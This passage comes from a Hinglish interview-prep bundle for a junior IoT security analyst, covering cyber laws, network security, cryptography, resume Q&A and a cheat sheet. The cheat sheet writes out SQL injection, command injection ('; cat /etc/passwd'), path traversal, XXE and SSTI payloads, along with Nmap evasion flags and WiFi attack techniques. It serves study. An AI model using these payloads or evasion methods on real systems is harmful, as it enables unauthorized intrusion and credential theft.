| **Section 66C** | Identity theft (using others' password/digital signature) | 3 years + Rs. 1 lakh fine |
| **Section 66D** | Cheating by personation using computer | 3 years + Rs. 1 lakh fine |
| **Section 66E** | Violation of privacy (publishing private images) | 3 years + Rs. 2 lakh fine |
| **Section 66F** | **Cyber Terrorism** | Life imprisonment |
| **Section 67** | Publishing obscene material online | 3 years + Rs. 5 lakh fine |
| **Section 69** | Govt power to intercept/monitor/decrypt info | — |
| **Section 70** | Protected Systems (Critical Infrastructure) | 10 years imprisonment |
| **Section 72** | Breach of confidentiality and privacy | 2 years + Rs. 1 lakh fine |

---

### Important Concepts:

#### CERT-In (Computer Emergency Response Team — India)
- India ki national cybersecurity agency
- Cyber incidents report karna mandatory
- 2022: 6-hour mandatory reporting rule for cyber incidents

#### National Cyber Security Policy 2013
- Critical infrastructure protect karna
- Secure cyber ecosystem develop karna
- National cybersecurity workforce build karna

---

### Global Cyber Laws:

| Country/Region | Law | Key Points |
|----------------|-----|------------|
| India | IT Act 2000 + 2008 Amendment | Criminal offenses, data protection |
| EU | GDPR 2018 | Data privacy, 72-hour breach notification |
| USA | CFAA (Computer Fraud and Abuse Act) | Unauthorized access federal crime |
| USA | HIPAA | Healthcare data protection |
| UK | Computer Misuse Act 1990 | Unauthorized access, modification |

---

### Responsible Disclosure / Bug Bounty Ethics:
- **Permission** — Sirf authorized systems test karo
- **Do No Harm** — Data mat churaao, services mat disrupt karo
- **Report Properly** — Vendor ko responsible disclosure
- **CVD (Coordinated Vulnerability Disclosure)** — Industry standard
- **Bug Bounty Programs** — HackerOne, Bugcrowd — legal authorized testing

> ⚠️ **Interview Tip:** "Ethical hacker always written permission leta hai. Bina permission ke testing illegal hai — IT Act Section 66 ke under criminal offense hai."

---

## ❓ Cyber Laws Q&A

**Q1: India mein unauthorized access ke liye kaunsa law apply hota hai?**
> A: IT Act 2000 Section 43 (civil) aur Section 66 (criminal) — 3 year imprisonment aur fine. Agar critical infrastructure pe attack ho toh Section 70 — 10 year imprisonment.

**Q2: GDPR kya hai?**
> A: EU General Data Protection Regulation — EU citizens ka personal data protect karta hai. Companies ko 72 hours mein data breach report karna hota hai. Violation pe up to 4% annual global turnover ya €20 million fine.

**Q3: Ethical hacker ko legal protection kaise milti hai?**
> A: Written authorization letter / signed agreement company se lena zaroori hai. Bug bounty programs pe registered hona chahiye. Scope clearly defined hona chahiye. Bina permission ke testing criminal offense hai.

---

# PART 3: NETWORK SECURITY — WAP, FIREWALL, IDS/IPS

## 🔥 FIREWALL KYA HOTA HAI?

**Kya hai?** Network traffic monitor aur control karta hai predefined security rules ke basis pe — trusted aur untrusted networks ke beech.

### Types:

#### 1. Packet Filter Firewall (Layer 3/4)
- IP address, port, protocol pe filter
- Stateless — har packet independently check
- Fast but basic

#### 2. Stateful Inspection Firewall
- Connection state track karta hai
- Established sessions ko track karta hai
- More secure than packet filter

#### 3. Application Layer Firewall (WAF)
- Layer 7 pe kaam karta hai
- HTTP traffic inspect karta hai
- SQLi, XSS detect kar sakta hai
- Examples: ModSecurity, Cloudflare WAF

#### 4. Next-Generation Firewall (NGFW)
- Traditional + Application awareness + IPS + SSL inspection
- Deep Packet Inspection (DPI)
- Examples: Palo Alto, Fortinet, Cisco ASA

### Firewall Rules (ACLs):
```
ALLOW TCP from 10.0.0.0/24 to ANY port 80,443
ALLOW TCP from ANY to 10.0.0.1 port 22 (SSH — restrict!)
DENY ALL (Default deny — best practice!)
```

**Firewall Bypass Techniques (Testing):**
- Port hopping
- Protocol tunneling (DNS tunneling)
- Encrypted payloads
- Fragmented packets

---

## 🚨 IDS vs IPS

| Feature | IDS | IPS |
|---------|-----|-----|
| Full Form | Intrusion Detection System | Intrusion Prevention System |
| Action | Sirf detect karta hai, alert karta hai | Detect + Block/Prevent |
| Position | Parallel (passive, out-of-band) | Inline (active, in-band) |
| Traffic impact | None | Slight latency |
| False positive | Alert only | Can block legitimate traffic |
| Example | Snort (detection mode), Suricata | Snort (prevention mode) |

### Detection Methods:

#### 1. Signature-Based
- Known attack patterns match karo (like antivirus)
- Fast, low false positives
- **Limitation:** New/zero-day attacks detect nahi karta

#### 2. Anomaly-Based
- Normal baseline establish karo, deviations flag karo
- Can detect new attacks
- **Limitation:** High false positives

#### 3. Hybrid
- Dono combination — production mein preferred

---

## 📶 WAP (Wireless Access Point)

**Kya hai?** Wired network ko wireless clients ke liye extend karta hai.

### WiFi Security Protocols:
| Protocol | Security Level | Vulnerability |
|---------|---------------|---------------|
| WEP | ❌ Very Weak | Cracked in minutes (aircrack-ng) |
| WPA | ⚠️ Weak | TKIP vulnerable |
| WPA2 | ✅ Good | KRACK attack, weak passwords |
| WPA3 | ✅✅ Best | SAE (Simultaneous Authentication of Equals) |

### WiFi Attacks:
- **Evil Twin AP:** Duplicate SSID se fake AP banana
- **Deauth Attack:** 802.11 deauthentication frames → users disconnect
- **WPA2 Cracking:** Handshake capture → offline brute force
- **PMKID Attack:** No handshake needed — faster cracking

---

## 🌐 PROXY vs REVERSE PROXY vs VPN

| Feature | Proxy | Reverse Proxy | VPN |
|---------|-------|---------------|-----|
| Protects | Client | Server | Client |
| Use | Anonymity, filtering | Load balancing, SSL termination | Full encrypted tunnel |
| Example | Squid Proxy | Nginx, Cloudflare | OpenVPN, WireGuard |

---

## 🏢 DMZ (Demilitarized Zone)

**Kya hai?** Network segment jahan public-facing servers (web, mail, DNS) hote hain — internet aur internal network ke beech.

```
Internet → [External Firewall] → DMZ (Web Server, Mail Server)
                              → [Internal Firewall] → Internal Network (Databases, Employees)
```

**Kyun?** Agar web server compromise ho jaaye — attacker directly internal network access nahi kar sakta.

---

## ❓ Network Security Q&A

**Q1: IDS aur IPS mein kya fark hai?**
> A: IDS sirf detect karke alert karta hai — passive. IPS detect + block karta hai — active. IPS inline hota hai traffic path mein, IDS out-of-band. DICE project mein IDS implement ki thi — real-time intrusion detection with 18% false positive reduction.

**Q2: Firewall bypass kaise karte hain (ethical testing)?**
> A: Techniques hain — port hopping (allowed ports se traffic), protocol tunneling (DNS/HTTP tunneling), encrypted payload, packet fragmentation. NGFW in sab ke against defense karta hai.

**Q3: WPA2 aur WPA3 mein kya fark hai?**
> A: WPA2 PSK (Pre-Shared Key) use karta hai — offline dictionary attacks possible after handshake capture. WPA3 SAE (Simultaneous Authentication of Equals) use karta hai — offline dictionary attacks practically impossible. WPA3 "forward secrecy" bhi provide karta hai.

**Q4: DMZ kyun important hai?**
> A: Public servers ko internet pe expose karna padta hai (web server, mail). Agar unhe directly internal network mein rakho aur compromise ho → pura internal network exposed. DMZ isolation create karta hai — compromise hone pe blast radius limited rahta hai.

**Q5: Apne DICE project mein IDS kaise implement ki?**
> A: Python aur MongoDB use kiya. Network traffic real-time monitor karta tha, anomaly detection algorithms se suspicious patterns flag karta tha, false positives 18% reduce kiye optimized rules aur ML-based baselining se.

---
*File 7 of 10 — Threading, Cyber Laws, Network Security Complete ✅*

---

## 8. 08_Resume_QA_Cryptography.md

Source: 08_Resume_QA_Cryptography.md

# 🟤 08 — RESUME-BASED Q&A + CRYPTOGRAPHY + IoT SECURITY
> **Rishu Kumar | Junior IoT Security Analyst Interview Prep | Round 2**

---

# PART 1: CRYPTOGRAPHY BASICS (Job Description Se)

## 🔐 HASHING KYA HOTA HAI?

**Kya hai?** Hashing ek one-way function hai jo any size ke data ko fixed-size "digest" mein convert karta hai.

**Properties:**
- **One-way:** Hash se original data recover nahi ho sakta
- **Deterministic:** Same input → same hash, always
- **Avalanche Effect:** Ek bit change → completely different hash
- **Fixed size:** Input chahe 1 byte ya 1GB — hash same size

### Common Hash Algorithms:
| Algorithm | Output Size | Status | Use |
|-----------|-------------|--------|-----|
| MD5 | 128-bit | ❌ Broken | Legacy (file checksums) |
| SHA-1 | 160-bit | ❌ Weak | Avoid |
| SHA-256 | 256-bit | ✅ Secure | SSL certificates, Bitcoin |
| SHA-512 | 512-bit | ✅ Very Secure | Password storage |
| bcrypt | Adaptive | ✅ Best for passwords | Password storage |
| HMAC | Varies | ✅ Secure | Message authentication |

### Real Example:
```
SHA-256("hello") = 2cf24dba5fb0a30e26e83b2ac5b9e29e1b161e5c1fa7425e73043362938b9824
SHA-256("hello!") = completely different hash
```

### Hashing in Security:
- **Password storage:** Never store plaintext — store hash
- **File integrity:** Download ke baad hash verify karo — tamper hua ya nahi
- **Digital signatures:** Sign a hash (faster than signing full document)
- **Certificates:** SSL certificate authenticity verify karna

### Rainbow Table Attack & Salt:
```
# Without salt — rainbow table attack possible
hash("password") = same hash every time

# With salt — rainbow table useless!
hash("password" + "random_salt_abc123") = unique hash
bcrypt automatically handles salting
```

---

## 🔒 ENCRYPTION KYA HOTA HAI?

**Kya hai?** Data ko unreadable format mein convert karna (ciphertext) — authorized party hi decrypt kar sake.

### Symmetric Encryption (Same Key):
- **Ek hi key** encrypt aur decrypt dono ke liye
- Fast, large data ke liye
- **Problem:** Key securely share kaise karo?

| Algorithm | Key Size | Status | Use |
|-----------|----------|--------|-----|
| DES | 56-bit | ❌ Broken | Avoid |
| 3DES | 168-bit | ⚠️ Slow | Legacy |
| AES-128 | 128-bit | ✅ Secure | Standard encryption |
| AES-256 | 256-bit | ✅ Military grade | High security |

**Real Example:** WhatsApp messages — AES se encrypt hote hain.

### Asymmetric Encryption (Public-Private Key Pair):
- **Do keys:** Public Key (sabko de sakte ho) + Private Key (secret rakho)
- Slow, small data ke liye (usually key exchange)
- **Solve karta hai:** Key distribution problem

| Algorithm | Use |
|-----------|-----|
| RSA | SSL/TLS, email encryption |
| ECC (Elliptic Curve) | Modern TLS, IoT (smaller keys, same security) |
| Diffie-Hellman | Key exchange |
| ElGamal | Digital signatures |

**Real Example:**
```
Alice wants to send Bob a secret message:
1. Alice gets Bob's PUBLIC KEY (anyone can have it)
2. Alice encrypts message with Bob's PUBLIC KEY
3. Only Bob's PRIVATE KEY can decrypt it!
```

### How HTTPS Works (Combining Both):
```
1. Client → "Hello" → Server (TLS handshake start)
2. Server → Public Key Certificate → Client
3. Client verifies certificate (trusted CA?)
4. Client generates session key → Encrypts with Server's Public Key → Sends
5. Server decrypts session key with Private Key
6. Now both have SAME session key (AES) → Symmetric encryption starts!
```

---

## ✍️ DIGITAL SIGNATURE KYA HOTI HAI?

**Kya hai?** Document ko authenticate karna aur tamper-proof banana — prove karna ki document genuine hai aur sender ne hi sign kiya.

```
Sender:  Document → Hash → Encrypt hash with PRIVATE KEY = Signature
                    Document + Signature → Send

Receiver: Get Signature → Decrypt with Sender's PUBLIC KEY → Get Hash
          Get Document → Calculate own Hash → Compare
          Match? ✅ Authentic. No match? ❌ Tampered!
```

**Use in IoT/Secure Boot:** Manufacturer firmware pe digital signature karta hai → Device boot ke time verify karta hai → Tampered firmware boot nahi hoti!

---

## 📋 PKI (Public Key Infrastructure)

**Kya hai?** Digital certificates manage karne ka framework — CA (Certificate Authority), certificates, revocation.

**Components:**
- **CA (Certificate Authority):** Certificates issue karta hai — trusted third party (DigiCert, Let's Encrypt, GlobalSign)
- **Certificate:** Public key + Identity info + CA's signature
- **CRL (Certificate Revocation List):** Revoked certificates list
- **OCSP:** Real-time certificate validity check

**IoT mein PKI:** USB tokens, smart cards, crypto tokens — inka security PKI pe based hai. Job description mein "PKI Token Security" yahi hai!

---

# PART 2: RESUME-BASED QUESTIONS & ANSWERS

## 🏆 PROJECT-SPECIFIC Q&A

### DICE — Dynamic Intelligence Countermeasures Engine:

**Q: DICE kya hai aur kaise banaya?**
> A: DICE ek AI-powered cybersecurity platform hai jo real-time intrusion detection karta hai. Maine Python aur MongoDB use kiya. Network traffic continuously monitor hoti hai, anomaly detection algorithms suspicious patterns flag karte hain. 18% false positive reduction achieve kiya optimized detection rules aur machine learning-based traffic baselining se.

**Q: False positive 18% reduce kaise kiya?**
> A: Pehle baseline establish ki normal traffic ki — kaunsa traffic normal hai network ke liye. Phir rule tuning ki — overly broad rules ko refine kiya. Whitelisting implement ki known-good traffic ke liye. Statistical analysis se threshold adjust kiya.

---

### PiGuard Pro — Network Security Dashboard:

**Q: PiGuard Pro mein kya kiya?**
> A: Raspberry Pi pe network security monitoring dashboard banaya. 20+ devices simultaneously monitor karta tha. Real-time traffic filtering implement ki — suspicious IPs/ports block hote the automatically. Monitoring efficiency 35% improve hui centralized dashboard se jo pehle manually check karna padta tha.

**Q: Raspberry Pi pe security monitoring kyun?**
> A: Raspberry Pi cost-effective aur power-efficient hai — 24/7 dedicated monitoring ke liye perfect. Ye IoT security concept demonstrate karta hai — embedded device pe security tools run karna. Industry mein bhi edge security devices aise hi kaam karte hain.

---

### ChatPi Hub — Secure Local Chat Server:

**Q: End-to-end encryption kaise implement ki?**
> A: RSA aur AES combination use kiya — RSA se session keys exchange hoti hain, AES se actual messages encrypt hote hain (same as HTTPS principle). 100% offline LAN communication — internet pe koi data nahi jaata. Key management implement kiya secure key storage ke liye.

---

## 🏅 CERTIFICATIONS-BASED Q&A

### CAP — Certified AppSec Practitioner:

**Q: CAP certification ke main topics kya the?**
> A: Application security fundamentals — OWASP Top 10, secure SDLC (Software Development Lifecycle), threat modeling, secure code review, web application pen testing methodology, authentication/authorization flaws.

**Q: SDLC mein security kab integrate karni chahiye?**
> A: "Shift Left" approach — development ke shuruaat mein hi. Requirements phase: threat modeling. Design: Secure architecture. Development: Secure coding practices, SAST. Testing: DAST, pen testing. Deployment: Security configuration. Operations: Monitoring, incident response. Baad mein fix karna zyada mehanga hota hai.

---

### Google Cybersecurity Certificate:

**Q: 8 certificates mein se kaunse topics cover kiye?**
> A: Foundations of Cybersecurity, Network Security, Linux & SQL, Assets Threats & Vulnerabilities, Detection & Response, Tcpdump & Wireshark, IDS & SIEM tools, Python for Automation. 85-99% grades.

---

## 🏆 CTF EXPERIENCE:

**Q: NCIIPC-AICTE Pentathon mein Rank 11 kaise achieve kiya?**
> A: National level competition mein 500+ teams se compete kiya. Web security, network penetration, cryptography, forensics challenges solve kiye. Team coordination important thi — har member apni expertise mein focus kara. Time management critical — limited time mein priority decide karna.

**Q: CTF mein kaunsi categories solve ki hain?**
> A: Resume ke according — Web security (SQLi, XSS, IDOR), Reverse Engineering (Ghidra use kiya), Forensics (file carving, steganography), Android security. Web aur forensics mein strongest hun.

---

## 🎓 INTERNSHIP-BASED Q&A

### Network Security Intern at Vapco Engineers:

**Q: 50+ endpoints pe assessment kaise kiya?**
> A: Systematic approach — pehle Nmap se network discovery kiya, open ports map kiye. Phir each service pe specific testing — web services pe Burp Suite, network services pe Wireshark. 15+ critical vulnerabilities identify kiye — jaise unpatched services, default credentials, insecure protocols (Telnet, FTP).

**Q: 20% risk reduction kaise achieve kiya?**
> A: Findings ko risk level ke basis pe prioritize kiya — Critical, High, Medium, Low. Critical vulnerabilities ke liye immediate mitigation recommend kiya — patch management, credential rotation, protocol upgrade (Telnet → SSH, FTP → SFTP). Detailed remediation roadmap provide kiya.

**Q: Security report kaise likhte hain?**
> A: Executive Summary (non-technical audience ke liye), Scope & Methodology, Findings (vulnerability details, risk rating, evidence/screenshot), Remediation Recommendations (specific actionable steps), Risk Matrix. CWE aur CVSS scores include karna important hai.

---

## 🧑‍💼 CLUB PRESIDENT — CyberHunter:

**Q: 100+ students ko train kiya — kaise approach kiya?**
> A: Beginner se advanced curriculum design kiya. Practical labs — VM-based environment mein hands-on practice. CTF competitions organize kiye — gamification se engagement badha. Guest speakers invite kiye industry se. 40% participation increase — consistent workshops aur real-world relevance se.

**Q: Apna teaching style kya tha?**
> A: "Learn by doing" approach. Theory + immediate practical. CTF challenges solve karke concepts reinforce kiye. Peer learning encourage kiya — senior students junior ko teach karte the.

---

## 💼 JOB DESCRIPTION SPECIFIC Q&A

**Q: Junior IoT Security Analyst ke role ke liye prepare kaise hain?**
> A: IoT security fundamentals — OWASP IoT Top 10 jaanta hun. Hardware interfaces — UART, JTAG, SPI ke baare mein aware hun. Firmware analysis — Ghidra se experience hai CTFs mein. Network traffic analysis — Wireshark expertise. PKI concepts — CAP certification mein cover kiya. CWE mapping — reports mein use kiya internship ke dauran.

**Q: Ghidra use kiya hai?**
> A: Haan — CTF competitions mein reverse engineering challenges ke liye. Binary ko disassemble karke, function analyze karke, hidden flags ya credentials dhundhna. Job mein ise firmware analysis ke liye use karunga — hardcoded passwords, cryptographic keys, debug symbols dhundhna.

**Q: Burp Suite basic se zyada experience hai?**
> A: Haan — CyberHunter Club mein training diya Burp Suite ka. Internship mein web application assessment ke liye use kiya. CAP certification ke liye intensive practice ki. SQLi, XSS, IDOR, authentication testing — sab Burp Suite se kiya.

**Q: Wireshark se kya experience hai?**
> A: Google Cybersecurity Certificate mein Wireshark dedicated module tha. Internship mein network traffic capture aur analyse kiya suspicious patterns ke liye. PiGuard Pro project mein network monitoring ke liye. Protocol analysis, filtering, stream following — comfortable hun.

**Q: OpenSSL use kiya hai?**
> A: Haan — cryptographic concepts practice ke liye. Certificate generation, hash verification, RSA key pair generation:
```bash
openssl genrsa -out private.key 2048          # RSA private key
openssl req -new -x509 -key private.key       # Self-signed cert
openssl dgst -sha256 -sign private.key file   # Digital signature
openssl enc -aes-256-cbc -in file -out enc    # AES encryption
```

**Q: CWE kya hota hai aur report mein kaise use karte hain?**
> A: CWE (Common Weakness Enumeration) — software weakness types ka standardized list. Example: CWE-89 = SQL Injection, CWE-79 = XSS, CWE-798 = Hardcoded Credentials. Report mein har finding ke saath CWE ID map karna professional reporting practice hai — developers immediately samajh jaate hain weakness kya hai.

---

## 🗣️ BEHAVIORAL QUESTIONS (Soft Skills):

**Q: Ek difficult security problem solve karne ka experience batao?**
> A: NCIIPC Pentathon mein ek particularly tricky web challenge tha — normal SQLi aur XSS payloads kaam nahi kar rahe the. Systematic approach liya — source code dekha, JS analyze kiya client-side mein, second-order injection try kiya. Eventually stored XSS with Unicode encoding bypass kiya.

**Q: Team mein kaise kaam karte ho?**
> A: CyberHunter Club mein 100+ students lead kiya — leadership experience hai. CTF competitions mein team coordination kiya — strengths ke basis pe divide kiya work. Communication clear rakhna important hai security teams mein.

**Q: Apni weakness kya hai?**
> A: Hardware hacking mein — physical circuit analysis, oscilloscope use — abhi seekh raha hun. IoT security mein hardware layer interesting hai aur is role mein sikhne ka mauka milega. (Honest + growth-oriented)

**Q: Ye role kyun chahte ho?**
> A: IoT security aur embedded systems mein genuine interest hai — PiGuard Pro aur DICE projects se ye reflect hota hai. Junior role mein senior engineers se sikhne ka mauka valuable hai. Company ka focus CCA-compliant cryptographic tokens pe hai — PKI aur cryptography ki strong foundation hai meri jo yahan apply hogi.

---

# FINAL TIPS FOR INTERVIEW 🎯

1. **Apne projects se connect karo** — Har answer mein apna experience mention karo
2. **OWASP yaad rakho** — Web Top 10, API Top 10, IoT Top 10
3. **Terminology sahi use karo** — CVE, CWE, CVSS, MITRE ATT&CK
4. **Practical demos ready rakho** — Burp, Nmap, Wireshark commands
5. **Ethical aspect highlight karo** — "Always with authorization", IT Act awareness
6. **Eager to learn attitude** — Junior role hai, learning mindset show karo
7. **Questions poochho** — "IoT devices ka current security stack kya hai team mein?" — shows genuine interest

---
*File 8 of 10 — Resume Q&A + Cryptography Complete ✅*

---

## 9. 09_Quick_Reference_CheatSheet.md

Source: 09_Quick_Reference_CheatSheet.md

# ⚡ 09 — QUICK REFERENCE CHEAT SHEET
> **Rishu Kumar | Last-Minute Revision | Junior IoT Security Analyst**

---

## 🔴 BURP SUITE — QUICK REFERENCE

```
PROXY → Browser se traffic intercept karo (127.0.0.1:8080)
INTRUDER → Automated attacks:
  ├─ Sniper      : 1 position, multiple payloads (password brute force)
  ├─ Battering   : Multiple positions, SAME payload
  ├─ Pitchfork   : Multiple positions, parallel lists (credential stuffing)
  └─ Cluster Bomb: Multiple positions, ALL combinations (max coverage)
REPEATER → Manual, ek-ek request modify karo
DECODER → Base64/URL/Hex encode-decode
SSL Intercept → Burp CA certificate install karo browser mein → MITM
```

---

## 🟠 API SECURITY — QUICK REFERENCE

```
OWASP API Top 10:
  API1: BOLA/IDOR — object ID badal ke doosra user ka data
  API2: Broken Auth — weak tokens, no rate limiting
  API3: BOPLA — mass assignment (role: admin add karna)
  API4: Resource Consumption — no rate limiting
  API5: Function Level Auth — /admin/* accessible by anyone
  API6: Business Logic — coupon unlimited use
  API7: SSRF — server se internal URLs fetch karwao
  API8: Misconfiguration — CORS *, verbose errors
  API9: Old API versions still running
  API10: Unsafe third-party API consumption

HTTP Methods: GET=read, POST=create, PUT=full update, PATCH=partial, DELETE=delete
Status: 200=OK, 401=Unauth, 403=Forbidden, 404=Not Found, 500=Server Error
JWT: Header.Payload.Signature — Payload visible to all! Don't store secrets in it
```

---

## 🟡 IoT / EMBEDDED — QUICK REFERENCE

```
MCU Types:  Arduino Uno(2KB RAM, 32KB Flash), ESP32(520KB, 4MB, WiFi+BT),
            Raspberry Pi 4(1-8GB RAM, SD card)

Memory:
  RAM  = Volatile, fast, runtime variables
  Flash = Non-volatile, firmware storage (erase in blocks)
  EEPROM = Non-volatile, byte-level erase, config storage
  ROM  = Fixed from factory, bootloader

Secure Boot Process:
  Power ON → ROM Bootloader → Verify Signature → Load Firmware → Verify → Boot
  Signature = SHA256(firmware) encrypted with Manufacturer Private Key
  Verify = Decrypt with Public Key (embedded in device) → Compare hash

IoT OWASP I1-I10:
  I1=Hardcoded passwords, I2=Insecure network services, I4=No secure update,
  I9=Insecure defaults, I10=No physical hardening (UART/JTAG exposed)

Debug Interfaces: UART(serial console), JTAG(debug/flash), SPI/I2C(chip comms)
```

---

## 🔴 INJECTIONS — QUICK REFERENCE

```
SQLi:
  Basic:    ' OR '1'='1  -- (auth bypass)
  Union:    ' UNION SELECT username,password FROM admin --
  Blind:    ' AND SLEEP(5) -- (time-based)
  Fix:      Parameterized queries / prepared statements

Command Injection:
  Attack:   ; cat /etc/passwd  |  ls  && whoami
  Fix:      Never execute OS commands from user input

XSS Types:
  Stored  = Database mein save, har user pe attack
  Reflected = URL mein, phishing
  DOM-based = Client-side JS vulnerable
  Fix: Output encoding, CSP headers, HttpOnly cookies

Path Traversal: ../../../etc/passwd → Fix: canonicalize path, allowlist
XXE: <!ENTITY xxe SYSTEM "file:///etc/passwd"> → Fix: disable external entities
SSTI: {{7*7}} → RCE possible → Fix: don't render user input in templates
```

---

## 🟢 NMAP — QUICK REFERENCE

```
SCAN TYPES:
  -sS = SYN Scan (stealth, half-open, root needed)
  -sT = TCP Connect (full connection, no root)
  -sU = UDP scan
  -sN = NULL scan (no flags, evasion)
  -sX = XMAS scan (FIN+PSH+URG)

USEFUL FLAGS:
  -p-    = All 65535 ports
  -p 80,443 = Specific ports
  -O     = OS detection
  -sV    = Service version
  -A     = Aggressive (OS+Version+Scripts+Traceroute)
  -Pn    = No ping (bypass ICMP block)
  -T0-5  = Timing (T0=slowest/stealth, T5=fastest/noisy)
  -D RND:10 = Decoy (fake IPs)
  -f     = Fragment packets (IDS evade)
  --source-port 53 = DNS port spoof
  -oN/-oX/-oA = Output formats

PORT STATES: open, closed, filtered, open|filtered

NSE Scripts:
  --script=vuln = vulnerability scan
  --script=smb-vuln-ms17-010 = EternalBlue
  --script=banner = service banners
```

---

## 🔵 NETWORKING — QUICK REFERENCE

```
OSI MODEL (Top→Bottom):
  L7 Application  → HTTP, DNS, FTP        → SQLi, XSS, DNS Spoof
  L6 Presentation → SSL/TLS               → SSL Strip, Weak cipher
  L5 Session      → NetBIOS               → Session hijack
  L4 Transport    → TCP/UDP, Ports        → Port scan, SYN flood
  L3 Network      → IP, ICMP              → IP spoof, MITM
  L2 Data Link    → Ethernet, ARP, MAC    → ARP spoof, MAC flood
  L1 Physical     → Cables, WiFi          → Physical tap, Evil twin

IP CLASSES:
  A: 1-126.x.x.x   (255.0.0.0)
  B: 128-191.x.x.x (255.255.0.0)
  C: 192-223.x.x.x (255.255.255.0)
  Private: 10.x, 172.16-31.x, 192.168.x.x

IMPORTANT PORTS:
  21=FTP(unsafe), 22=SSH, 23=Telnet(unsafe!), 25=SMTP, 53=DNS
  80=HTTP, 110=POP3, 143=IMAP, 443=HTTPS, 3306=MySQL, 3389=RDP

DEVICES:
  Hub    = L1, broadcast all (security risk!)
  Switch = L2, MAC-based unicast
  Router = L3, IP routing, NAT

ARP SPOOF DETECT: Wireshark → arp filter → same MAC multiple IPs = Spoofing!
```

---

## 🦈 WIRESHARK — QUICK REFERENCE FILTERS

```
DISPLAY FILTERS:
  ip.addr == 192.168.1.1         # Specific host
  tcp.port == 80                 # Port 80
  http                           # HTTP only
  http.request.method == "POST"  # POST requests
  http contains "password"       # Find passwords
  dns                            # DNS traffic
  arp                            # ARP packets
  tcp.flags.syn==1 && tcp.flags.ack==0  # SYN scan detect
  !(ip.addr == 192.168.1.1)      # Exclude host

USEFUL ACTIONS:
  Follow TCP Stream → readable conversation
  Statistics → Protocol Hierarchy → traffic breakdown
  Analyse → Expert Information → errors/warnings
  Edit → Find Packet → search in data

CAPTURE FILTERS (BPF):
  host 192.168.1.1
  port 80
  not port 22
  net 192.168.1.0/24
```

---

## 🔐 CRYPTOGRAPHY — QUICK REFERENCE

```
HASHING:
  MD5=broken, SHA-1=weak, SHA-256=✅, SHA-512=✅, bcrypt=✅ (passwords)
  Properties: One-way, Deterministic, Fixed size, Avalanche effect
  Salt → Defeats rainbow table attacks

SYMMETRIC (Same key):
  DES=broken, AES-128=✅, AES-256=military grade
  Use: Bulk data encryption (fast)
  Problem: Key distribution

ASYMMETRIC (Public-Private keypair):
  RSA, ECC (IoT preferred — smaller keys)
  Public key = encrypt, Private key = decrypt
  Use: Key exchange, digital signatures, SSL

HTTPS FLOW:
  1. TLS Handshake → Server sends public key certificate
  2. Client verifies CA signature
  3. Client encrypts AES session key with server's public key
  4. Both share session key → AES symmetric encryption starts

DIGITAL SIGNATURE:
  Sign:   hash(document) → encrypt with PRIVATE KEY
  Verify: decrypt with PUBLIC KEY → compare with hash(document)
  Use in Secure Boot: Firmware authenticity verification

PKI: CA → Issues certificates → Maps identity to public key
IoT PKI: USB tokens, smart cards, crypto tokens
```

---

## 🔒 SECURITY STANDARDS — QUICK REFERENCE

```
OWASP TOP 10 (Web 2021):
  A01: Broken Access Control
  A02: Cryptographic Failures
  A03: Injection (SQLi, XSS, Command Injection)
  A04: Insecure Design
  A05: Security Misconfiguration
  A06: Vulnerable Components
  A07: Auth Failures
  A08: Software & Data Integrity (Secure Boot!)
  A09: Logging Failures
  A10: SSRF

CWE IMPORTANT:
  CWE-89  = SQLi
  CWE-79  = XSS
  CWE-78  = Command Injection
  CWE-798 = Hardcoded Credentials
  CWE-200 = Information Exposure
  CWE-287 = Improper Authentication

FRAMEWORKS:
  MITRE ATT&CK = Attack techniques matrix
  CVE = Specific vulnerability identifier
  CVSS = Severity scoring (0-10): Critical=9-10, High=7-9, Med=4-7, Low=0-4
```

---

## 📋 INDIA CYBER LAWS — QUICK REFERENCE

```
IT Act 2000 Key Sections:
  Sec 43  = Unauthorized access (civil)
  Sec 66  = Computer offense criminal (3 years)
  Sec 66C = Identity theft (3 years)
  Sec 66E = Privacy violation — intimate images
  Sec 66F = Cyber terrorism (LIFE IMPRISONMENT)
  Sec 70  = Critical infrastructure attack (10 years)

CERT-In: National cybersecurity agency — report incidents here
Mandatory: 6-hour incident reporting rule (2022)
GDPR: EU law — 72-hour breach notification, up to 4% revenue fine
CFAA: USA — unauthorized computer access federal crime
```

---

## 🛡️ NETWORK SECURITY DEVICES — QUICK REFERENCE

```
FIREWALL TYPES:
  Packet Filter = L3/L4, IP/Port based, stateless
  Stateful      = Connection tracking
  WAF           = L7, HTTP inspection, SQLi/XSS detect
  NGFW          = All-in-one, DPI, IPS integrated

IDS vs IPS:
  IDS = Detect only, out-of-band (passive)
  IPS = Detect + Block, inline (active)
  Detection: Signature-based (known) vs Anomaly-based (behavior)

WiFi Security:
  WEP=❌broken, WPA=❌weak, WPA2=✅(KRACK vulnerable), WPA3=✅✅best
  Attacks: Evil Twin, Deauth, WPA2 handshake capture+offline crack, PMKID

DMZ = Isolation zone for public servers (web, mail, DNS)
  Internet → External FW → [DMZ: Web Server] → Internal FW → Internal Network

VPN = Encrypted tunnel, protects client
Reverse Proxy = Protects server (nginx, Cloudflare)
```

---

## 🎯 INTERVIEW DAY CHECKLIST

- [ ] Resume ki copy print ki ya phone mein hai?
- [ ] Burp Suite ke 4 Intruder types yaad hain?
- [ ] OWASP Web + API + IoT Top 10 yaad hain?
- [ ] Secure Boot process step-by-step explain kar sakte ho?
- [ ] Nmap stealth techniques yaad hain?
- [ ] Apne 3 projects confidently explain kar sakte ho?
- [ ] IT Act Sections 66, 66F, 70 yaad hain?
- [ ] CWE numbers yaad hain (SQLi=89, XSS=79)?
- [ ] Cryptography — symmetric vs asymmetric clear hai?
- [ ] HTTPS handshake step-by-step explain kar sakte ho?

---

## 💡 LAST-MINUTE POWER LINES

> *"Burp Suite essentially ek controlled MITM attack hai — HTTPS decrypt karne ke liye apna CA certificate browser mein install karte hain."*

> *"Secure Boot manufacturer ki private key se signed firmware verify karta hai — tampered firmware ki signature match nahi karti, device boot nahi hota."*

> *"SQL Injection mein user data interpreter ke paas command ban jaata hai — fix: parameterized queries mein data aur query alag-alag treat hote hain."*

> *"Nmap -sS half-open scan hai — connection complete nahi karta isliye logs mein appear hone ke chances kam hote hain."*

> *"Pen tester aur attacker mein ek hi fark hota hai — written authorization."*

---
*File 9 of 9 — Quick Reference Cheat Sheet ✅*
*All files ready for: 01-BurpSuite, 02-API, 03-IoT, 04-Injections, 05-Nmap, 06-Networking+Wireshark, 07-Threading+CyberLaws+NetworkSecurity, 08-Resume+Crypto, 09-CheatSheet*

